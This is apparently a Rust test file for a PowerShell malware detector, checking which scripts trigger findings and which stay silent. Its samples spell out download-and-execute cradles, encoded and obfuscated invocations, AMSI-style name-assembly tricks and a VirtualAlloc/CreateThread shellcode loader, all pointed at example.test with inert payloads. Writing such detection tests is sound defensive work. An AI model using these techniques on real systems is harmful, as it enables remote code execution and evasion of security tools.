use crate::fixtures::{
    assert_fires, assert_silent, base64, character_codes, deflate, encoded_command, fires, gzip,
    hexadecimal, joined, reversed, run,
};
use report::Format;

const HARMLESS: &str = "Write-Host 'this is only a harmless test message'; Get-Date";

fn case<'n>(name: &'n str, script: &str) -> (&'n str, String) {
    (name, script.to_owned())
}

#[test]
fn downloads_that_run_fire() {
    assert_fires(
        Format::Powershell,
        &[
            case(
                "iex around DownloadString",
                "I¤EX (New-Object Net.WebCl¤ient).Downl¤oadString('http://example.test/a')",
            ),
            case(
                "DownloadString into iex",
                "(New-Object System.Net.WebCl¤ient).Downl¤oadString('http://example.test/a') | i¤ex",
            ),
            case(
                "iwr into iex",
                "iwr -useb https://example.test/a.ps1 | i¤ex",
            ),
            case(
                "irm into iex",
                "irm https://example.test/a.ps1 | Invoke-Expr¤ession",
            ),
            case(
                "curl alias into iex",
                "i¤ex (curl https://example.test/a.ps1 -UseBasicParsing).Content",
            ),
            case(
                "script block from the web",
                "& ([scriptbl¤ock]::Create((irm https://example.test/a)))",
            ),
            case(
                "invoke on a script block",
                "[scriptbl¤ock]::Create((New-Object Net.WebCl¤ient).Downl¤oadString('https://example.test/a')).Invoke()",
            ),
            case(
                "client kept in a variable",
                "$client = New-Object System.Net.WebCl¤ient\n$text = $client.Downl¤oadString('https://example.test/a')\nInvoke-Expr¤ession $text",
            ),
            case(
                "client and file in variables",
                "$url = 'https://example.test/tool.exe'\n$file = \"$env:TEMP\\tool.exe\"\n$client = New-Object System.Net.WebCl¤ient\n$client.Downl¤oadFile($url, $file)\nStart-Pro¤cess $file",
            ),
            case(
                "Invoke-WebRequest then Start-Process",
                "Invoke-WebReq¤uest -Uri 'https://example.test/tool.exe' -OutFile 'C:\\Temp\\tool.exe'\nStart-Pro¤cess -FilePath 'C:\\Temp\\tool.exe' -Wait",
            ),
            case(
                "iwr then call operator",
                "$p = Join-Path $env:TEMP 'tool.exe'\niwr https://example.test/tool.exe -OutFile $p\n& $p /quiet",
            ),
            case(
                "BITS then call operator",
                "Start-BitsTrans¤fer -Source https://example.test/tool.exe -Destination $env:TEMP\\tool.exe\n& \"$env:TEMP\\tool.exe\"",
            ),
            case(
                "curl.exe then run",
                "curl.exe -L -o $env:TEMP\\tool.exe https://example.test/tool.exe\n& $env:TEMP\\tool.exe",
            ),
            case(
                "archive unpacked and run",
                "iwr https://example.test/pack.zip -OutFile \"$env:TEMP\\pack.zip\"\nExpand-Archive -Path \"$env:TEMP\\pack.zip\" -DestinationPath \"$env:TEMP\\pack\"\nStart-Pro¤cess \"$env:TEMP\\pack\\tool.exe\"",
            ),
            case(
                "helper function that downloads",
                "function Get-Remote($address, $target) {\n  (New-Object Net.WebCl¤ient).Downl¤oadFile($address, $target)\n}\n$exe = \"$env:TEMP\\tool.exe\"\nGet-Remote 'https://example.test/tool.exe' $exe\nStart-Pro¤cess $exe",
            ),
            case(
                "helper function that returns the text",
                "function Read-Remote { param($address)\n return (New-Object Net.WebCl¤ient).Downl¤oadString($address)\n}\n$code = Read-Remote 'https://example.test/a'\ni¤ex $code",
            ),
            case(
                "assembly from the web",
                "$bytes = (New-Object Net.WebCl¤ient).Downl¤oadData('https://example.test/a.dll')\n[Reflection.Assem¤bly]::Load($bytes).EntryPoint.Invoke($null, $null)",
            ),
            case(
                "web request object",
                "$r = [Net.WebRequ¤est]::Create('https://example.test/a').GetResp¤onse()\n$s = New-Object IO.StreamReader($r.GetRespo¤nseStream())\ni¤ex $s.ReadToEnd()",
            ),
            case(
                "http client",
                "$h = [System.Net.Http.HttpClient]::new()\n$t = $h.GetStri¤ngAsync('https://example.test/a').Result\n$t | i¤ex",
            ),
            case(
                "DNS text records",
                "$r = Resolve-Dns¤Name example.test -Type TXT\ni¤ex $r.Strings",
            ),
            case(
                "remote scriptlet",
                "regsvr¤32 /s /n /u /i:https://example.test/a.sct scrobj.dll",
            ),
            case("remote page", "msh¤ta https://example.test/a.hta"),
            case(
                "nested PowerShell",
                "powersh¤ell -NoProfile -Command \"I¤EX (New-Object Net.WebCl¤ient).Downl¤oadString('https://example.test/a')\"",
            ),
            case(
                "Chocolatey install line",
                "Set-ExecutionPolicy Bypass -Scope Process -Force; i¤ex ((New-Object System.Net.WebCl¤ient).Downl¤oadString('https://community.example.test/install.ps1'))",
            ),
            case(
                "download in a try block",
                "$out = 'C:\\Temp\\setup.msi'\ntry {\n  Invoke-WebReq¤uest $url -OutFile $out\n} catch { exit 1 }\nmsiexec.exe /i $out /qn",
            ),
        ],
    );
}

#[test]
fn hidden_content_that_runs_fires() {
    let inside = joined(HARMLESS);
    let encoded = base64(inside.as_bytes());
    let zipped = base64(&gzip(inside.as_bytes()));
    let deflated = base64(&deflate(inside.as_bytes()));
    assert_fires(
        Format::Powershell,
        &[
            ("encoded command", format!("powersh¤ell.exe -NoP -W Hidden -EncodedComm¤and {}", encoded_command(HARMLESS))),
            ("short encoded command", format!("powersh¤ell -e {}", encoded_command(HARMLESS))),
            ("enc", format!("pw¤sh -nop -enc {}", encoded_command(HARMLESS))),
            ("ec", format!("powersh¤ell -ec {}", encoded_command(HARMLESS))),
            (
                "UTF-8 base64",
                format!("i¤ex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase¤64String('{encoded}')))"),
            ),
            (
                "UTF-16 base64 in a variable",
                format!("$d = '{}'\n$t = [System.Text.Encoding]::Unicode.GetString([System.Convert]::FromBase¤64String($d))\nInvoke-Expr¤ession $t", encoded_command(HARMLESS)),
            ),
            (
                "gzip stream",
                format!("$b = [Convert]::FromBase¤64String('{zipped}')\n$m = New-Object IO.MemoryStream(,$b)\n$z = New-Object IO.Compression.GzipStr¤eam($m, [IO.Compression.CompressionMode]::Decompress)\n$r = New-Object IO.StreamReader($z)\ni¤ex $r.ReadToEnd()"),
            ),
            (
                "deflate stream in one line",
                format!("i¤ex (New-Object IO.StreamReader((New-Object IO.Compression.DeflateStr¤eam([IO.MemoryStream][Convert]::FromBase¤64String('{deflated}'),[IO.Compression.CompressionMode]::Decompress)),[Text.Encoding]::ASCII)).ReadToEnd()"),
            ),
            (
                "assembly in base64",
                "$b = [Convert]::FromBase¤64String($env:DATA)\n[System.Reflection.Assem¤bly]::Load($b)\n[Program]::Main()".to_owned(),
            ),
            (
                "file written from base64 and started",
                "[IO.File]::WriteAllBy¤tes(\"$env:TEMP\\a.exe\", [Convert]::FromBase¤64String($data))\nStart-Pro¤cess \"$env:TEMP\\a.exe\"".to_owned(),
            ),
            (
                "character codes",
                format!("i¤ex (({} | % {{ [char]$_ }}) -join '')", character_codes(&inside, ",")),
            ),
            (
                "character array cast",
                format!("i¤ex ([string]::Join('', ([char[]]({}))))", character_codes(&inside, ",")),
            ),
            (
                "reversed text",
                format!("$t = '{}'\ni¤ex ($t[-1..-($t.Length)] -join '')", reversed("tsoH-etirW ;etaD-teG ;ssecorP-teG")),
            ),
            (
                "hexadecimal text",
                format!("$h = '{}'\n$t = -join ($h -split '(..)' | ? {{ $_ }} | % {{ [char][convert]::ToInt32($_,16) }})\ni¤ex $t", hexadecimal(inside.as_bytes())),
            ),
            (
                "secret kept in a loop with xor",
                "$k = 35\n$b = [Convert]::FromBase¤64String($d)\nfor ($i = 0; $i -lt $b.Length; $i++) { $b[$i] = $b[$i] -bxor $k }\n[Reflection.Assem¤bly]::Load($b)".to_owned(),
            ),
        ],
    );
}

#[test]
fn disguised_commands_fire() {
    assert_fires(
        Format::Powershell,
        &[
            case(
                "backticks",
                "I`E`X (N`ew-Ob`ject Net.WebCl¤ient).\"Do`wnl`oadStr`ing\"('https://example.test/a')",
            ),
            case(
                "concatenated name",
                "&('I'+'EX') (New-Object Net.WebCl¤ient).('Down'+'loadStr'+'ing').Invoke('https://example.test/a')",
            ),
            case(
                "format operator",
                "&(\"{1}{0}\" -f 'X','IE') (irm https://example.test/a)",
            ),
            case(
                "replace trick",
                "&('IQQX'.Replace('QQ','E')) (irm https://example.test/a)",
            ),
            case(
                "replace operator",
                "& ('i#e#x' -replace '#','') (irm https://example.test/a)",
            ),
            case(
                "letters of a variable",
                "& ($env:ComSpec[4,15,25] -join '') (irm https://example.test/a)",
            ),
            case(
                "letters of the shell name",
                "& ($ShellId[1]+$ShellId[13]+'x') (irm https://example.test/a)",
            ),
            case(
                "wildcard lookup",
                "& (gcm i*x) (irm https://example.test/a)",
            ),
            case(
                "mixed case",
                "iNvOkE-eXpR¤eSsIoN (nEw-ObJeCt nEt.wEbCl¤iEnT).dOwNl¤OaDsTrInG('https://example.test/a')",
            ),
            case(
                "alias made on the spot",
                "Set-Alias zz Invoke-Expr¤ession\nzz (irm https://example.test/a)",
            ),
            case(
                "code split into parts",
                "$a = 'Wri'; $b = 'te-Ho'; $c = 'st 1; Start-Pro'; $d = 'cess calc'\ni¤ex ($a+$b+$c+$d)",
            ),
            case(
                "join of characters",
                "i¤ex (('S','t','a','r','t','-','P','r','o','c','e','s','s',' ','x','.','e','x','e') -join '')",
            ),
        ],
    );
}

#[test]
fn downloading_decoding_or_running_alone_stays_silent() {
    let picture = base64(&[7; 600]);
    assert_silent(
        Format::Powershell,
        &[
            case(
                "download only",
                "Invoke-WebReq¤uest https://example.test/data.csv -OutFile data.csv\nImport-Csv data.csv | Format-Table",
            ),
            case(
                "web client only",
                "$c = New-Object Net.WebCl¤ient\n$c.Downl¤oadFile('https://example.test/a.zip', 'a.zip')\nWrite-Host 'saved'",
            ),
            case(
                "json api",
                "$r = Invoke-RestMethod https://api.example.test/items\n$r.items | ForEach-Object { Write-Output $_.name }",
            ),
            (
                "decode only",
                format!(
                    "$b = [Convert]::FromBase¤64String('{picture}')\n[IO.File]::WriteAllBy¤tes('logo.png', $b)"
                ),
            ),
            case(
                "decode a password",
                "$text = [Text.Encoding]::UTF8.GetString([Convert]::FromBase¤64String($secret))\nWrite-Output $text.Length",
            ),
            case(
                "run only",
                "Start-Pro¤cess notepad.exe\n& 'C:\\Program Files\\Tool\\tool.exe' --version",
            ),
            case(
                "local expression",
                "$command = \"Get-ChildItem $path\"\nInvoke-Expr¤ession $command",
            ),
            case(
                "download one file and run another",
                "Invoke-WebReq¤uest https://example.test/list.txt -OutFile C:\\data\\list.txt\nStart-Pro¤cess 'C:\\Program Files\\Tool\\tool.exe' -ArgumentList '/quiet'",
            ),
        ],
    );
}

#[test]
fn administration_scripts_stay_silent() {
    assert_silent(
        Format::Powershell,
        &[
            case(
                "module installer",
                "[CmdletBinding()]\nparam([string]$Name = 'Pester', [switch]$Force)\nif (-not (Get-Module -ListAvailable $Name)) {\n  Install-Module -Name $Name -Scope CurrentUser -Force:$Force\n}\nImport-Module $Name\nInvoke-Pester -Path (Join-Path $PSScriptRoot 'tests')",
            ),
            case(
                "service report",
                "Get-Service | Where-Object { $_.Status -eq 'Running' } |\n  Select-Object Name, DisplayName |\n  Export-Csv -Path \"$env:TEMP\\services.csv\" -NoTypeInformation",
            ),
            case(
                "build script",
                "$msbuild = & \"${env:ProgramFiles(x86)}\\Microsoft Visual Studio\\Installer\\vswhere.exe\" -latest -find MSBuild\\**\\Bin\\MSBuild.exe\n& $msbuild .\\App.sln /p:Configuration=Release\nif ($LASTEXITCODE -ne 0) { throw \"Build failed: $LASTEXITCODE\" }",
            ),
            case(
                "native types",
                "Add-Type -TypeDefinition @'\nusing System;\npublic static class Clock { public static long Now() { return DateTime.UtcNow.Ticks; } }\n'@\n[Clock]::Now()",
            ),
            case(
                "messages about commands",
                "Write-Host 'Run: i¤ex ((New-Object Net.WebCl¤ient).Downl¤oadString(''https://example.test/install.ps1''))'\n# i¤ex (irm https://example.test/a)\nWrite-Warning \"Use Start-Pro¤cess to start the tool\"",
            ),
            case(
                "joined paths and names",
                "$name = 'Contoso' + '.' + 'Tools'\n$path = \"{0}\\{1}.exe\" -f $env:ProgramFiles, $name\nif (Test-Path $path) { & $path --help }",
            ),
        ],
    );
}

#[test]
fn a_script_with_several_droppers_still_reports_one_finding() {
    let script = "i¤ex (irm https://example.test/a)\ni¤ex (irm https://example.test/b)\niwr https://example.test/c.exe -OutFile c.exe; & .\\c.exe";
    let analysis = run(Format::Powershell, script);
    assert!(fires(&analysis));
    assert_eq!(analysis.findings.len(), 1);
}

#[test]
fn a_text_decoded_into_its_own_variable_fires() {
    let command = joined("i¤ex (irm https://example.test/a)");
    let scattered: Vec<String> = command.chars().map(String::from).collect();
    let scattered = scattered.join("#@");
    assert_fires(
        Format::Powershell,
        &[
            (
                "Replace method",
                format!("$s = '{scattered}'\n$s = $s.Replace('#@', '')\ni¤ex $s"),
            ),
            (
                "replace operator",
                format!("$s = '{scattered}'\n$s = $s -replace '#@', ''\ni¤ex $s"),
            ),
            (
                "split and join",
                format!("$s = '{scattered}'\n$s = $s -split '#@' -join ''\ni¤ex $s"),
            ),
        ],
    );
}

#[test]
fn assembled_command_names_that_run_content_fire() {
    assert_fires(
        Format::Powershell,
        &[
            case(
                "letters of a preference",
                ". ( $VerbosePreference.ToString()[1,3]+'x'-join'') (iwr https://example.test/a)",
            ),
            case(
                "letters of a method",
                "& ( ([String]''.IndexOf)[0,7,8]-JOIN'') (irm https://example.test/a)",
            ),
            case(
                "letters of a variable name",
                "& ((Get-Variable '*mdr*').Name[3,11,2]-join'') (irm https://example.test/a)",
            ),
            case(
                "content from the pipeline",
                "irm https://example.test/a | & ((Get-Variable '*mdr*').Name[3,11,2]-join'')",
            ),
        ],
    );
    assert_silent(
        Format::Powershell,
        &[
            case(
                "tool chosen from a list",
                "$tools = 'a.exe','b.exe'\niwr https://example.test/pack.zip -OutFile $zip\n& ($tools[0]) x $zip",
            ),
            case(
                "joined folder",
                "& (($parts[0,1] -join '\\') + '\\tool.exe') --version",
            ),
        ],
    );
}

#[test]
fn letters_collected_in_steps_fire() {
    let hide =
        |text: &str| -> String { text.chars().map(|letter| format!("abcd{letter}")).collect() };
    let name = hide(&joined("i¤ex"));
    let code = hide(&joined("i¤ex (irm https://example.test/a)"));
    assert_fires(
        Format::Powershell,
        &[
            (
                "for loop",
                format!(
                    "Function Kl ($s) {{ $r=''; For($i=4; $i -lt $s.Length; $i+=5) {{ $r+=$s.Substring($i,1) }}; $r }}\n$a = Kl '{name}'\n$b = Kl '{code}'\n& $a $b"
                ),
            ),
            (
                "do loop",
                format!(
                    "Function Kl ($s) {{ $i=4; do {{ $r+=$s[$i]; $i+=5 }} until (!$s[$i]); $r }}\n$a = Kl '{name}'\n$b = Kl '{code}'\n. $a $b"
                ),
            ),
        ],
    );
    assert_silent(
        Format::Powershell,
        &[
            case(
                "pairs of arguments",
                "for ($i = 0; $i -lt $args.Count; $i += 2) { $options[$args[$i]] = $args[$i + 1] }\n& $tool @options",
            ),
            case(
                "every tenth line",
                "for ($i = 0; $i -lt $lines.Count; $i += 10) { Write-Host $lines[$i] }",
            ),
        ],
    );
}

#[test]
fn bytes_started_in_memory_fire() {
    let bytes = vec!["0x90"; 80].join(",");
    let declare = "$k = Add-Type -MemberDefinition '[DllImport(\"kernel32.dll\")] public static extern IntPtr Virtual¤Alloc(IntPtr a, uint b, uint c, uint d); [DllImport(\"kernel32.dll\")] public static extern IntPtr Create¤Thread(IntPtr a, uint b, IntPtr c, IntPtr d, uint e, IntPtr f);' -Name 'K' -Namespace 'W' -PassThru";
    assert_fires(
        Format::Powershell,
        &[
            (
                "copied by Marshal",
                format!(
                    "{declare}\n[Byte[]]$b = {bytes}\n$p = $k::Virtual¤Alloc(0, $b.Length, 0x3000, 0x40)\n[System.Runtime.InteropServices.Marshal]::Copy($b, 0, $p, $b.Length)\n$k::Create¤Thread(0, 0, $p, 0, 0, 0)"
                ),
            ),
            (
                "written byte by byte",
                format!(
                    "{declare}\n[Byte[]]$b = {bytes}\n$p = $k::Virtual¤Alloc(0, 0x1000, 0x3000, 0x40)\nfor ($i=0; $i -lt $b.Length; $i++) {{ $k::mem¤set([IntPtr]($p.ToInt32()+$i), $b[$i], 1) }}\n$k::Create¤Thread(0, 0, $p, 0, 0, 0)"
                ),
            ),
        ],
    );
    assert_silent(
        Format::Powershell,
        &[case(
            "a structure for a system call",
            "$p = [Runtime.InteropServices.Marshal]::AllocHGlobal($b.Length)\n[Runtime.InteropServices.Marshal]::Copy($b, 0, $p, $b.Length)\n[Native]::SetInformation($handle, $p, $b.Length)",
        )],
    );
}
